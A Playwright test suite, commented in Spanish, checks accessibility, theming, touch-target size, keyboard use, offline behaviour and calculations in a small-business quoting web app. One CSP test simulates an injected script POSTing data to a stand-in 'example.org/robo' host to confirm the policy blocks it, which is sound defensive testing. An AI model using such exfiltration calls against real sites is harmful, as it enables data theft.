/**
 * Calidad transversal con datos de ejemplo: accesibilidad (axe, WCAG 2.2 AA),
 * responsive (sin scroll horizontal), teclado, tema oscuro, offline (PWA) y persistencia.
 */
import AxeBuilder from '@axe-core/playwright';
import { expect, test } from '@playwright/test';
import { loadDemo, noHorizontalScroll, skipWelcome } from './helpers';

const ROUTES = [
  '/',
  '/productos',
  '/productos/nuevo',
  '/costos/compras',
  '/costos/compras/nueva',
  '/costos/gastos',
  '/costos/gastos/nuevo',
  '/costos/calculadora',
  '/presupuestos',
  '/ventas',
  '/ventas/nueva',
  '/clientes',
  '/clientes/nuevo',
  '/proveedores',
  '/gastos-generales',
  '/gastos-generales/nuevo',
  '/categorias',
  '/estadisticas',
  '/personalizacion',
  '/configuracion',
  '/respaldo',
  '/nube',
  '/informacion',
  '/mas',
  '/stock',
  '/gastos',
  '/envios',
  '/ventas/nueva?tipo=pedido',
];

async function axe(page: import('@playwright/test').Page, where: string) {
  // Medir con la pantalla quieta: sin transiciones de tema ni animaciones de entrada en curso.
  await page.waitForFunction(() => !document.documentElement.classList.contains('theme-anim') && document.getAnimations().every((a) => a.playState !== 'running' || a.effect?.getTiming().iterations === Infinity), null, { timeout: 5000 }).catch(() => undefined);
  const r = await new AxeBuilder({ page: page as unknown as ConstructorParameters<typeof AxeBuilder>[0]['page'] }).withTags(['wcag2a', 'wcag2aa', 'wcag21a', 'wcag21aa', 'wcag22aa']).analyze();
  const summary = r.violations.map((v) => `${v.id}: ${v.nodes.map((n) => n.target.join(' ')).slice(0, 3).join(' | ')}`);
  expect(summary, `violaciones axe en ${where}`).toEqual([]);
}

test.describe('con datos de ejemplo', () => {
  test.beforeEach(async ({ page }) => {
    await loadDemo(page);
  });

  test('todas las pantallas: axe sin violaciones y sin scroll horizontal', async ({ page }) => {
    test.setTimeout(180_000);
    for (const r of ROUTES) {
      await page.goto(`/#${r}`);
      await expect(page.locator('#page-title')).toBeVisible();
      await page.waitForTimeout(150);
      await axe(page, r);
      await noHorizontalScroll(page);
    }
    // Pantallas de detalle reales
    await page.goto('/#/presupuestos');
    await page.getByRole('link', { name: /María González/ }).click();
    await expect(page.locator('#page-title')).toContainText('Presupuesto');
    await axe(page, 'detalle de presupuesto');
    await noHorizontalScroll(page);
    await page.getByRole('button', { name: 'PDF y WhatsApp' }).click();
    await expect(page.getByRole('article')).toBeVisible();
    await axe(page, 'documento');
    await noHorizontalScroll(page);
    await page.goto('/#/productos');
    await page.getByRole('link', { name: /Sábana Ajustable/ }).click();
    await axe(page, 'detalle de producto');
    await noHorizontalScroll(page);
    await page.getByRole('button', { name: 'Compartir' }).click();
    await expect(page.getByRole('dialog', { name: 'Compartir producto' })).toBeVisible();
    await axe(page, 'compartir producto');
    await page.goto('/#/ventas');
    await page.getByRole('link', { name: /V-00002/ }).click();
    await expect(page.locator('#page-title')).toContainText('Venta V-00002');
    await axe(page, 'detalle de venta');
    await noHorizontalScroll(page);
  });

  test('paletas pastel en claro y oscuro también cumplen contraste', async ({ page }) => {
    for (const [mode, palette] of [['Claro', 'Durazno'], ['Oscuro', 'Lavanda'], ['Claro', 'Limón']] as const) {
      await page.goto('/#/personalizacion');
      await page.getByRole('tab', { name: '(+) Pasteles' }).click();
      await page.getByText(palette, { exact: true }).click();
      await page.getByText(mode, { exact: true }).click();
      await expect(page.locator('html')).toHaveAttribute('data-pastel', 'true');
      for (const r of ['/', '/ventas', '/personalizacion']) {
        await page.goto(`/#${r}`);
        await expect(page.locator('#page-title')).toBeVisible();
        await page.waitForTimeout(150);
        await axe(page, `${r} (${palette}, ${mode})`);
      }
    }
  });

  test('tema oscuro también cumple contraste', async ({ page }) => {
    await page.goto('/#/personalizacion');
    await page.getByText('Oscuro', { exact: true }).click();
    await expect(page.locator('html')).toHaveAttribute('data-theme', 'dark');
    for (const r of ['/', '/productos', '/presupuestos', '/costos/calculadora', '/gastos', '/ventas/nueva?tipo=pedido']) {
      await page.goto(`/#${r}`);
      await expect(page.locator('#page-title')).toBeVisible();
      await axe(page, `${r} (oscuro)`);
    }
    // persiste tras recargar
    await page.reload();
    await expect(page.locator('html')).toHaveAttribute('data-theme', 'dark');
  });

  test('tema Shitakoi (familia) en claro y oscuro: logo QM con sello y contraste AA', async ({ page }) => {
    await page.goto('/#/configuracion');
    await page.getByRole('radio', { name: /Shitakoi/ }).click();
    await expect(page.locator('html')).toHaveAttribute('data-skin', 'shitakoi');
    for (const mode of ['Claro', 'Oscuro']) {
      await page.goto('/#/personalizacion');
      await page.getByText(mode, { exact: true }).click();
      for (const r of ['/', '/productos', '/gastos', '/calculadora', '/configuracion', '/ventas/nueva?tipo=pedido']) {
        await page.goto(`/#${r}`);
        await expect(page.locator('#page-title')).toBeAttached();
        await axe(page, `${r} (Shitakoi, ${mode})`);
      }
    }
    // Volver al diseño de Chediek Home (predeterminado) con el logo CH
    await page.goto('/#/configuracion');
    await page.getByRole('radio', { name: /Chediek Home/ }).click();
    await expect(page.locator('html')).toHaveAttribute('data-skin', 'chediek');
    await page.reload();
    await expect(page.locator('html')).toHaveAttribute('data-skin', 'chediek');
  });

  test('paleta personalizada: se aplica al instante con contraste ajustado y se puede deshacer', async ({ page }) => {
    await page.goto('/#/personalizacion');
    const before = await page.evaluate(() => getComputedStyle(document.documentElement).getPropertyValue('--accent'));
    await page.getByRole('tab', { name: 'Personalizado' }).click();
    await page.getByLabel('Color personalizado').fill('#ffee00'); // amarillo: ilegible sin ajuste
    // aplicado al instante en toda la app
    await expect.poll(() => page.evaluate(() => getComputedStyle(document.documentElement).getPropertyValue('--accent'))).not.toBe(before);
    await expect(page.getByText(/Se ajustó el tono/)).toBeVisible();
    const ratio = await page.evaluate(() => {
      const hex = getComputedStyle(document.documentElement).getPropertyValue('--accent').trim();
      const n = parseInt(hex.slice(1), 16);
      const ch = (c: number) => ((c /= 255) <= 0.03928 ? c / 12.92 : ((c + 0.055) / 1.055) ** 2.4);
      const L = 0.2126 * ch((n >> 16) & 255) + 0.7152 * ch((n >> 8) & 255) + 0.0722 * ch(n & 255);
      return (1 + 0.05) / (L + 0.05);
    });
    expect(ratio).toBeGreaterThanOrEqual(4.5);
  });

  test('modo cliente oculta datos internos en pantalla', async ({ page }) => {
    await page.goto('/#/presupuestos');
    await page.getByRole('link', { name: /María González/ }).click();
    await expect(page.getByTestId('quote-profit')).toBeVisible();
    await page.getByLabel('Más acciones del presupuesto').click();
    await page.getByRole('button', { name: /Ocultar datos internos/ }).click();
    await expect(page.getByTestId('quote-profit')).toHaveCount(0);
    await expect(page.getByText('Interno · no se comparte')).toHaveCount(0);
  });

  test('presupuesto enviado queda congelado aunque cambien los costos', async ({ page }) => {
    await page.goto('/#/presupuestos');
    await page.getByRole('link', { name: /María González/ }).click();
    const total = await page.getByTestId('quote-total').innerText();
    const profit = await page.getByTestId('quote-profit').innerText();
    // Nueva compra mucho más cara de la mesa
    await page.goto('/#/costos/compras/nueva');
    await page.getByRole('button', { name: 'Agregar artículo' }).click();
    await page.getByLabel('Producto', { exact: true }).selectOption({ label: 'Sábana Ajustable Cásatex' });
    await page.getByLabel('Cantidad').fill('1');
    await page.getByLabel('Precio unit.').fill('999999');
    await page.getByRole('button', { name: 'Guardar compra' }).click();
    await expect(page.getByText('Compra guardada. Costos actualizados.')).toBeVisible();
    await page.goto('/#/presupuestos');
    await page.getByRole('link', { name: /María González/ }).click();
    await expect(page.getByTestId('quote-total')).toHaveText(total);
    await expect(page.getByTestId('quote-profit')).toHaveText(profit);
  });
});

/**
 * Ley de Fitts (docs/LEYES-UX.md): en el celular todo lo que se toca mide al menos 48 × 48 px.
 * Quedan fuera los enlaces dentro de un párrafo y el enlace «Saltar al contenido» (sólo teclado).
 * Si falla, el mensaje dice qué elemento, en qué pantalla y cuánto mide.
 */
async function objetivosChicos(page: import('@playwright/test').Page) {
  return page.evaluate(() => {
    const SEL = 'a[href],button,input:not([type=hidden]),select,textarea,summary,[role=button],[role=tab],[role=switch],[role=checkbox],[role=radio],[role=menuitem],[role=option],[tabindex="0"]';
    const out: string[] = [];
    const vistos = new Set<Element>();
    for (const el of Array.from(document.querySelectorAll<HTMLElement>(SEL))) {
      if (el.closest('[aria-hidden="true"], [inert], .sr-only, .visually-hidden')) continue;
      if ((el as HTMLButtonElement).disabled) continue;
      let t: HTMLElement = el;
      // Casillas y botones de opción: cuenta toda la etiqueta que los envuelve.
      if (el instanceof HTMLInputElement && ['checkbox', 'radio', 'color', 'file'].includes(el.type)) t = (el.closest('label') as HTMLElement) ?? el;
      if (el instanceof HTMLInputElement && el.id) {
        const lab = document.querySelector<HTMLElement>(`label[for="${el.id}"]`);
        if (lab && ['checkbox', 'radio'].includes(el.type)) t = lab;
      }
      if (vistos.has(t)) continue;
      vistos.add(t);
      const cs = getComputedStyle(t);
      if (cs.visibility === 'hidden' || cs.display === 'none' || Number(cs.opacity) < 0.05) continue;
      const r = t.getBoundingClientRect();
      if (r.width === 0 || r.height === 0) continue;
      if (r.bottom < 0 || r.right < 0 || r.left > innerWidth) continue;
      if (el.tagName === 'A' && el.closest('p, li > p, .prose')) continue;
      if (el.matches('.skip-link, [href="#main"]')) continue;
      if (r.width < 47.5 || r.height < 47.5) {
        const nombre = (el.getAttribute('aria-label') || el.textContent || (el as HTMLInputElement).placeholder || el.getAttribute('title') || el.tagName).trim().replace(/\s+/g, ' ').slice(0, 40);
        out.push(`«${nombre}» ${Math.round(r.width)}×${Math.round(r.height)}`);
      }
    }
    return out;
  });
}

test('Fitts: en el celular todo lo tocable mide 48 px o más (claro y oscuro)', async ({ page }, info) => {
  test.skip(info.project.name !== 'mobile', 'Se mide en el celular');
  test.setTimeout(240_000);
  await loadDemo(page);
  const fallas: string[] = [];
  for (const tema of ['Claro', 'Oscuro'] as const) {
    await page.goto('/#/personalizacion');
    await page.getByText(tema, { exact: true }).click();
    for (const r of ROUTES) {
      await page.goto(`/#${r}`);
      await expect(page.locator('#page-title')).toBeVisible();
      await page.waitForTimeout(150);
      for (const f of await objetivosChicos(page)) fallas.push(`${r} (${tema}): ${f}`);
    }
  }
  expect([...new Set(fallas)], 'objetivos táctiles de menos de 48 px').toEqual([]);
});

test('teclado: enlace para saltar al contenido y foco visible', async ({ page }) => {
  await page.goto('/');
  await skipWelcome(page);
  await expect(page.locator('#page-title')).toBeVisible(); // la pantalla terminó de montarse
  await page.keyboard.press('Tab');
  const skip = page.getByRole('link', { name: 'Saltar al contenido' });
  await expect(skip).toBeFocused();
  await page.keyboard.press('Enter');
  await expect(page.locator('#main')).toBeFocused();
  await page.keyboard.press('Tab');
  const outline = await page.evaluate(() => getComputedStyle(document.activeElement!).outlineStyle);
  expect(outline).not.toBe('none');
});

test('respeta prefers-reduced-motion', async ({ browser }) => {
  const ctx = await browser.newContext({ reducedMotion: 'reduce' });
  const page = await ctx.newPage();
  await page.goto('http://localhost:4173/');
  const d = await page.evaluate(() => getComputedStyle(document.querySelector('.btn') ?? document.body).transitionDuration);
  expect(['0s', '1e-05s', '0.00001s']).toContain(d.split(',')[0]!.trim());
  await ctx.close();
});

test('offline: la app (PWA) abre sin conexión, guarda y conserva datos', async ({ page, context }, info) => {
  test.skip(info.project.name !== 'desktop', 'Se verifica una vez');
  await page.goto('/');
  await skipWelcome(page);
  await page.evaluate(async () => {
    await navigator.serviceWorker.register('./sw.js');
    await navigator.serviceWorker.ready;
  });
  await page.reload(); // ahora controlado por el service worker
  await page.waitForFunction(() => !!navigator.serviceWorker.controller);
  // Precarga los fragmentos de las pantallas que se usarán offline
  for (const r of ['/clientes', '/clientes/nuevo']) {
    await page.goto(`/#${r}`);
    await expect(page.locator('#page-title')).toBeVisible();
  }
  await context.setOffline(true);
  await page.reload();
  await expect(page.locator('#page-title')).toBeVisible();
  await page.goto('/#/clientes/nuevo');
  await page.getByLabel('Nombre o razón social').fill('Cliente Offline');
  await page.getByRole('button', { name: 'Guardar cliente' }).click();
  await expect(page.getByRole('heading', { name: 'Cliente Offline' })).toBeVisible();
  await page.reload();
  await page.goto('/#/clientes');
  await expect(page.getByRole('link', { name: /Cliente Offline/ })).toBeVisible();
  await expect(page.getByRole('link', { name: /Solo en este dispositivo|Nube: sin sesión/ }).first()).toBeAttached();
  await context.setOffline(false);
});

test('recorrido completo sólo con teclado: crear presupuesto y abrir el documento', async ({ page }, info) => {
  test.skip(info.project.name !== 'desktop', 'Teclado físico: escritorio');
  await loadDemo(page);
  /** Avanza con Tab hasta que el foco esté en el control con ese nombre accesible (sin usar el mouse). */
  async function tabTo(name: RegExp, max = 120) {
    for (let i = 0; i < max; i++) {
      await page.keyboard.press('Tab');
      const label = await page.evaluate(() => {
        const el = document.activeElement as HTMLElement | null;
        if (!el || el === document.body || el.id === 'main') return '';
        return (el.getAttribute('aria-label') ?? el.innerText ?? '').trim();
      });
      if (name.test(label)) return;
    }
    throw new Error(`No se alcanzó ${name} con el teclado`);
  }
  await tabTo(/^Presupuestos$/);
  await page.keyboard.press('Enter');
  await expect(page.locator('#page-title')).toHaveText('Presupuestos');
  await tabTo(/Nuevo presupuesto/);
  await page.keyboard.press('Enter');
  await expect(page.getByRole('dialog')).toBeVisible();
  await page.keyboard.type('martin');
  await tabTo(/Martín Gómez/);
  await page.keyboard.press('Enter');
  await expect(page.locator('#page-title')).toContainText('Presupuesto CH-');
  await tabTo(/Agregar producto/);
  await page.keyboard.press('Enter');
  await page.keyboard.type('Velas');
  await tabTo(/Velas Aromáticas/);
  await page.keyboard.press('Enter');
  await expect(page.getByLabel('Descripción comercial')).toHaveValue(/Velas Aromáticas/);
  await tabTo(/^Cant\.$|^1$/, 40).catch(() => {});
  await tabTo(/Guardar borrador/);
  await page.keyboard.press('Enter');
  await expect(page.getByText('Borrador guardado')).toBeVisible();
  await page.keyboard.press('Shift+Tab');
  await tabTo(/PDF y WhatsApp/);
  await page.keyboard.press('Enter');
  await expect(page.locator('#page-title')).toContainText('Documento CH-');
  await expect(page.getByRole('article')).toContainText('Martín Gómez');
  await expect(page.getByRole('article')).toContainText('Velas Aromáticas');
});


test('escribir apenas se abre una pantalla: el foco no se roba al primer campo', async ({ page }) => {
  await page.goto('/#/productos');
  await expect(page.locator('#page-title')).toHaveText('Productos');
  await page.getByRole('link', { name: 'Nuevo producto' }).first().click();
  const name = page.getByLabel('Nombre *');
  await name.waitFor();
  await name.focus();
  await page.keyboard.type('Producto tipeado rápido', { delay: 15 }); // ~350 ms escribiendo
  await expect(name).toHaveValue('Producto tipeado rápido');
  await expect(name).toBeFocused();
});

test('seguridad: la Content-Security-Policy está activa y no bloquea ninguna función', async ({ page }) => {
  const violations: string[] = [];
  page.on('console', (m) => {
    if (/Content Security Policy|Refused to/i.test(m.text())) violations.push(m.text());
  });
  page.on('pageerror', (e) => violations.push(String(e)));
  await loadDemo(page);
  const csp = await page.locator('meta[http-equiv="Content-Security-Policy"]').getAttribute('content');
  expect(csp).toContain("default-src 'self'");
  expect(csp).toContain("object-src 'none'");
  expect(csp).not.toContain("'unsafe-eval'");
  // Sólo se habilita compilar WebAssembly (núcleo en Rust), nunca eval() de JavaScript.
  expect(csp).toContain("script-src 'self' 'wasm-unsafe-eval'");
  for (const r of ROUTES) {
    await page.goto(`/#${r}`);
    await expect(page.locator('#page-title')).toBeVisible();
  }
  // PDF real (jsPDF cargado bajo demanda) y apertura de WhatsApp
  await page.goto('/#/presupuestos');
  await page.getByRole('link', { name: /María González/ }).click();
  await page.getByRole('button', { name: 'PDF y WhatsApp' }).click();
  const [download] = await Promise.all([page.waitForEvent('download'), page.getByRole('button', { name: 'Descargar PDF' }).click()]);
  expect(download.suggestedFilename()).toMatch(/\.pdf$/);
  // Un script inyectado no puede enviar datos a otro servidor
  const blocked = await page.evaluate(async () => {
    try {
      await fetch('https://example.org/robo', { method: 'POST', body: 'x' });
      return false;
    } catch {
      return true;
    }
  });
  expect(blocked).toBe(true);
  const unexpected = violations.filter((v) => !v.includes('example.org'));
  expect(unexpected, 'violaciones de CSP o errores de página').toEqual([]);
});

test.describe('núcleo de cálculo lento (WebAssembly)', () => {
  // El service worker podría servir el .wasm desde su caché: se bloquea para poder demorarlo.
  test.use({ serviceWorkers: 'block' });

  test('el inicio se dibuja sin errores y completa los importes cuando carga el núcleo', async ({ page }) => {
    await loadDemo(page);
    const errors: string[] = [];
    page.on('pageerror', (e) => errors.push(e.message));
    page.on('console', (m) => m.type() === 'error' && errors.push(m.text()));
    let release!: () => void;
    const gate = new Promise<void>((r) => (release = r));
    await page.route('**/*.wasm', async (route) => {
      await gate;
      await route.continue();
    });
    await page.reload();
    await expect(page.getByRole('heading', { name: 'Hola, Chediek Home' })).toBeVisible();
    await expect(page.locator('[aria-busy="true"]').first()).toBeVisible();
    release();
    await expect(page.locator('[aria-busy="true"]')).toHaveCount(0, { timeout: 20_000 });
    await expect(page.getByText(/\$\d[\d.]*(,\d{2})?/).first()).toBeVisible();
    expect(errors).toEqual([]);
  });
});
